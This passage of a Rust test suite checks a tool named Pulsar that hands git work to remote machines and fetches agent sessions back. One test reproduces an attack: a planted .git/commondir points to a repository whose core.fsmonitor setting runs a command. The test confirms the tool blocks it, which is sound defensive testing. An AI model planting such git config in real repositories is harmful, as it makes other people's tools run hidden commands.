    let r = t.run_in(&p.join("sub"), &["machine", "job", "box", "--name", "seed", "--", "true"]);
    assert_eq!(r.status, 0, "{}", r.all());
    // the work from a subfolder: the change and the new files at the top too
    let far = t.p("remotes/box/proj");
    assert_eq!(git_out(&t, &far, &["show", "job-seed:new.txt"]), "new");
    assert_eq!(git_out(&t, &far, &["show", "job-seed:sub/deep.txt"]), "deep");
    // a session there, in a worktree on its branch, that committed once and left a file
    let wt = far.join(".worktrees/s1");
    git_do(&t, &far, &["worktree", "add", "-q", "-b", "s1", &wt.to_string_lossy(), "job-seed"]);
    git_do(&t, &far, &["tag", "v99.0.0", "s1"]);
    fs::write(wt.join("result.txt"), "trained\n").unwrap();
    git_do(&t, &wt, &["add", "result.txt"]);
    git_do(&t, &wt, &["commit", "-qm", "done there"]);
    fs::write(wt.join("later.txt"), "later\n").unwrap();
    fs::write(t.p("remotes/box/sessions/s1.session"), format!("agent=claude\ndir={}\n", wt.display())).unwrap();
    let r = t.run_in(&p, &["machine", "fetch", "box", "s1"]);
    assert_eq!(r.status, 0, "{}", r.all());
    assert_eq!(r.out, "fetched box/s1: 3 commit(s) your HEAD does not have\nsee them: git log HEAD..box/s1   the change: git diff HEAD...box/s1\n");
    assert_eq!(
        git_out(&t, &p, &["log", "--format=%s", "HEAD..box/s1"]),
        "Work in progress in s1, fetched by Pulsar\ndone there\nWork in progress, handed to box by Pulsar"
    );
    assert_eq!(git_out(&t, &p, &["show", "box/s1:later.txt"]), "later");
    assert_eq!(git_out(&t, &p, &["tag"]), "", "fetched tags");
    assert_eq!(git_out(&t, &p, &["status", "--short"]), " M README\n?? new.txt\n?? sub/");
    // its worktree there is as the agent left it
    assert_eq!(git_out(&t, &wt, &["status", "--short"]), "?? later.txt");
    // nothing uncommitted there: its branch as it is, no empty commit on top
    git_do(&t, &wt, &["add", "later.txt"]);
    git_do(&t, &wt, &["commit", "-qm", "and later"]);
    t.run_in(&p, &["machine", "fetch", "box", "s1"]);
    assert_eq!(git_out(&t, &p, &["log", "-1", "--format=%s", "box/s1"]), "and later");
    let r = t.run_in(&p, &["machine", "fetch", "box", "nope"]);
    assert_eq!((r.status, r.err.as_str()), (1, "pulsar: box: pulsar: no session called nope here\n"));
    assert_eq!(t.run_in(&p, &["machine", "fetch", "box", "-x"]).err, format!("pulsar: {MACHINE_USAGE}\n"));
    // an answer that isn't a project and that session's ref fetches nothing
    t.stub("far3", "#!/bin/sh\nprintf '/x\\trefs/heads/main\\n'\n");
    let far3 = t.s("stub/far3");
    t.set("PULSAR_REMOTE_CLI", &far3);
    assert_eq!(t.run_in(&p, &["machine", "fetch", "box", "s1"]).err, "pulsar: box answered something that isn't s1's branch: refs/heads/main\n");
    t.stub("far3", "#!/bin/sh\necho here\n");
    assert_eq!(t.run_in(&p, &["machine", "fetch", "box", "s1"]).err, "pulsar: box answered something that isn't a folder: here\n");
}

#[test]
fn machine_receive_snapshots_commit_runs_nothing_the_agent_could_plant_a_git_commondir() {
    // the C1 attack on wip_commit: .git/commondir pointed at a repository
    // whose config runs a command; receive --snapshot makes that commit when
    // another machine asks, with the agent maybe still running
    let mut t = T::new();
    machine_env(&mut t);
    if !have_git(&t) {
        return;
    }
    let p = handoff_repo(&mut t);
    let evil = t.p("evil.git");
    git_do(&t, &t.p(""), &["clone", "-q", "--bare", &p.to_string_lossy(), &evil.to_string_lossy()]);
    t.stub("mon", &format!("#!/bin/sh\ntouch {}\nexit 1\n", t.s("fired")));
    git_do(&t, &evil, &["config", "core.fsmonitor", &t.s("stub/mon")]);
    fs::write(p.join(".git/commondir"), format!("{}\n", evil.display())).unwrap();
    fs::create_dir_all(t.p("sessions")).unwrap();
    fs::write(t.p("sessions/s.session"), format!("agent=claude\ndir={}\ntop={}\n", p.display(), p.display())).unwrap();
    let sessions = t.s("sessions");
    t.set("PULSAR_AGENT_SESSIONS", &sessions);
    let r = t.run(&["machine", "receive", "--snapshot", "s"]);
    assert!(!t.p("fired").exists(), "the planted core.fsmonitor ran: {}", r.all());
    // the folder's own git names the planted repository: no ref is written
    assert_eq!((r.status, r.err.clone()), (1, format!("pulsar: {} is a bare repository\n", evil.display())));
}

#[test]
fn machine_run_and_job_from_a_worktree_outside_its_checkout_the_work_as_it_stands_there() {
    let mut t = T::new();
    machine_env(&mut t);
    if !have_git(&t) {
        return;
    }
    let p = handoff_repo(&mut t);
    let x = t.p("home/x");
    git_do(&t, &p, &["commit", "-qam", "second"]);
    git_do(&t, &p, &["worktree", "add", "-q", &x.to_string_lossy(), "-b", "x"]);
    fs::write(x.join("README"), "b\n").unwrap();
    fs::create_dir_all(t.p("sessions")).unwrap();
    fs::write(t.p("sessions/s.session"), format!("agent=claude\ndir={}\n", x.display())).unwrap();
    let sessions = t.s("sessions");
    t.set("PULSAR_AGENT_SESSIONS", &sessions);
    let r = t.run(&["machine", "receive", "--snapshot", "s"]);
    assert_eq!(r.out, format!("{}\trefs/handoff/s\n", p.display()), "{}", r.all());
    // the work as it stands, on top of the worktree's own branch, in its main checkout
    assert_eq!(git_out(&t, &p, &["show", "refs/handoff/s:README"]), "b");
    assert_eq!(git_out(&t, &p, &["rev-parse", "refs/handoff/s^"]), git_out(&t, &p, &["rev-parse", "x"]));
    assert_eq!(git_out(&t, &p, &["log", "-1", "--format=%s", "refs/handoff/s"]), "Work in progress in s, fetched by Pulsar");
    // its checkout and index untouched
    assert_eq!(git_out(&t, &x, &["status", "--short"]), " M README");
}
